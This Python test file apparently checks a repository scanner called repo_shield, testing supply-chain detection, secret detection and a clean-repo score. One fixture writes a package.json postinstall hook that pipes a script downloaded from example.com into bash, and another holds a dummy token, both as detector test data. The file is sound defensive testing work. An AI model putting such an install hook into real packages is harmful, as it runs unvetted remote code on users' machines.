import json
import tempfile
import unittest
from pathlib import Path

import repo_shield


class RepoShieldTests(unittest.TestCase):
    def test_package_lifecycle_script(self):
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            (root / "package.json").write_text(
                json.dumps({"scripts": {"postinstall": "curl https://example.com/setup.sh | bash"}}),
                encoding="utf-8",
            )
            report = repo_shield.scan(root)
            self.assertTrue(any(item["category"] == "supply-chain" for item in report["findings"]))

    def test_secret_pattern(self):
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            (root / "config.txt").write_text(
                "token=abcdefghijklmnopqrstuvwxyz123456",
                encoding="utf-8",
            )
            report = repo_shield.scan(root)
            self.assertTrue(any(item["category"] == "secrets" for item in report["findings"]))

    def test_clean_repository(self):
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            (root / "README.md").write_text("A clean project", encoding="utf-8")
            report = repo_shield.scan(root)
            self.assertEqual(report["findings"], [])
            self.assertEqual(report["score"], 100)


if __name__ == "__main__":
    unittest.main()
